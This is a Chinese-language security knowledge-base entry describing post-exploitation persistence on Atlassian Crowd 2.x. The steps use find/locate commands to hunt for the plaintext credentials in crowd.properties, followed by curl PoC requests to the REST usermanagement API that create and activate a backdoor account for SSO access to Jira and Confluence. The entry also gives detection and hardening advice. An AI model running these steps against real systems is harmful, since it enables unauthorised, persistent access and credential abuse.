---
id: web-java-component-crowd-properties-rest-usermanagement-create-user
title: Atlassian Crowd 凭 crowd.properties 应用凭据调用 REST usermanagement 创建并激活账号
type: scenario
domain: web
path: web/java/component
technique: crowd-properties-rest-usermanagement-create-user
tags:
- java
- atlassian
- crowd
- rest-api
- usermanagement
- post-exploitation
- persistence
- credential
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
affected_versions: v.2.x（原文标记）
verification:
  verified_by: V1210
  verified_at: '2026-12-14T03:40:50+08:00'
  notes: 已对照原文全文与全部32张图片核对；POST创建返回201、PUT激活返回204、crowd.properties应用凭据与v.2.x版本标记、目标2.11.2页脚、最终Jira登录均与原文一致；无未验证点
url: /docs/web/java/component/web-java-component-crowd-properties-rest-usermanagement-create-user/
draft: false
kb_aliases:
- crowd.properties
- application.name application.password
- Crowd REST 建号
- /crowd/rest/usermanagement/latest/user
- Crowd 用户激活
- Crowd REST usermanagement
- Atlassian Crowd 应用凭据
---

## 一句话结论

拿到 Atlassian Crowd 的应用凭据（集成应用或服务端 `crowd.properties` 中的 `application.name` / `application.password`，明文保存）或 Crowd 管理员账号后，可以用 HTTP Basic 认证直接调用 Crowd REST usermanagement API 创建新用户，再 PUT `active=true` 激活，随后以该账号登录 Crowd 统一认证接入的 Jira/Confluence 等应用，实现不破坏原有数据的访问维持。

## 原理

- Crowd 是 Atlassian 的 SSO/用户目录服务，集成应用通过 `crowd.properties` 中的 `application.name` 与 `application.password` 向 Crowd 认证；Crowd 3.0 之前服务端自身也用该文件保存配置，文件中的密码为明文，读到文件即获得可用的 Basic 认证凭据。
- Crowd REST API 的 usermanagement 资源（`/crowd/rest/usermanagement/latest/user`、`/1/user`）接受 HTTP Basic 认证：应用凭据只要对其认证目录有创建/更新用户权限即可建号；Crowd 管理员账号同样可用（原文：只要有管理员密码就能通过 REST 实现）。
- 建号 POST 成功后返回 `201 Created`；新建用户默认未激活，需要再 PUT `{"active":"true"}`（返回 `204 No Content`）才能通过认证。激活后该账号即可通过 Crowd SSO 登录接入应用（原文最终登录进 Jira）。
- 为什么成立：Crowd 把应用/管理员凭据当作 REST 的认证主体，授权模型只校验该主体对目录的权限；凭据明文落盘在 `crowd.properties`，文件读权限即可转化为 API 权限；账号创建属于正常业务功能，不依赖任何漏洞。

## 触发条件

- 已获得 Crowd 服务器或某个 Crowd 集成应用的文件读/命令执行权限，能读取 `crowd.properties`；或已获得 Crowd 管理员账号口令。
- `crowd.properties` 中的 `application.password` 为明文，且对应应用对目标目录拥有创建/更新用户权限（默认权限视 Crowd 配置而定，原文环境可直接建号）。
- Crowd REST 接口（`/crowd/rest/usermanagement/`）可从攻击位置访问，版本为 2.x（原文标记；目标为 2.11.2）。Crowd 3.0 起服务端不再使用 `crowd.properties`（配置迁入数据库），但 CrowdID 与集成应用侧的文件仍存在并用于向 Crowd 认证。
- 目标未对新建账号强制 MFA/审批，或新账号可直接登录接入应用。

## 利用步骤

1. 定位配置文件：`locate crowd.properties` 或 `find / -name crowd.properties`（常见于 Crowd 的 `WEB-INF/classes` 及集成应用的 `WEB-INF/classes`）。
2. 读取 `application.name` / `application.password`（原文为明文；若走管理员路线则使用管理员账号口令）。
3. 创建用户：POST `.../crowd/rest/usermanagement/latest/user?username=<new_user>`，成功返回 `201 Created`。
4. 激活用户：PUT `.../crowd/rest/usermanagement/1/user?username=<new_user>`，body 为 `{"name":"<new_user>","active":"true"}`，成功返回 `204 No Content`。
5. 用新账号登录 Crowd 或其接入的 Jira/Confluence 等应用（原文登录成功，进入 Jira 个人资料页）。

## PoC

```bash
# 创建用户（Basic 认证可用应用凭据或 Crowd 管理员凭据）
curl -i -X POST 'http://<crowd_host>/crowd/rest/usermanagement/latest/user?username=<new_user>' \
  -H 'Content-type: application/json' -H 'Accept: application/json' \
  -u '<application.name 或管理员账号>:<对应口令>' \
  -d '{"email":"<mail>","name":"<new_user>","password":{"value":"<new_pass>"}}'
# -> HTTP/1.1 201 Created

# 激活用户
curl -i -X PUT 'http://<crowd_host>/crowd/rest/usermanagement/1/user?username=<new_user>' \
  -H 'Content-Type: application/json' -H 'Accept: application/json' \
  -u '<application.name 或管理员账号>:<对应口令>' \
  --data '{"name":"<new_user>","active":"true"}'
# -> HTTP/1.1 204 No Content
```

原文截图中的 URL、账号与口令均已打码，上例按原文参数结构还原为占位符。

## 变体与关联

- 凭据来源：`crowd.properties`（应用凭据，Atlassian 社区示例即 `-umyappname:myapppass`）或 Crowd 管理员账号；前者常见于被攻陷的集成应用主机，后者来自口令泄露/复用。
- 版本差异：Crowd 3.0 起服务端 `crowd.properties` 不再使用（设置迁移到数据库），但 CrowdID 与其他集成应用仍使用该文件；API 路径 `latest` 与 `1` 在原文 2.11.2 上均可工作。
- 与"改库替换管理员口令哈希"相比：本手法只新增账号、不破坏既有数据；原文在 MySQL 中看到的是加密口令、明确放弃替换管理员哈希后才转向 REST 建号。
- 关联：`[[web-java-component-crowd-cve-2019-11580-pdkinstall-plugin-rce]]`（拿到 Crowd 主机权限的入口）、`[[web-java-component-confluence-config-db-pkcs5s2-credential]]`（Atlassian 配置文件明文数据库凭据的后渗透）。

## 检测与防御

- 审计 Crowd 审计日志/REST 访问日志中来自非常规来源的 `POST /crowd/rest/usermanagement/*/user` 与 `PUT .../user`（201/204），尤其是创建后立即激活、随后登录的行为。
- 收紧应用权限：在 Crowd 的 Application/Directory 授权中取消普通集成应用对目录的"创建/更新用户"权限，只保留认证所需的最小权限。
- 保护 `crowd.properties`：限制文件读权限，避免应用服务器被拿下后直接泄露应用凭据；定期轮换 application.password。
- 管理员账号强口令 + MFA；监控新账号创建与异常登录；发现异常建号后禁用账号、轮换应用凭据并排查入口主机。
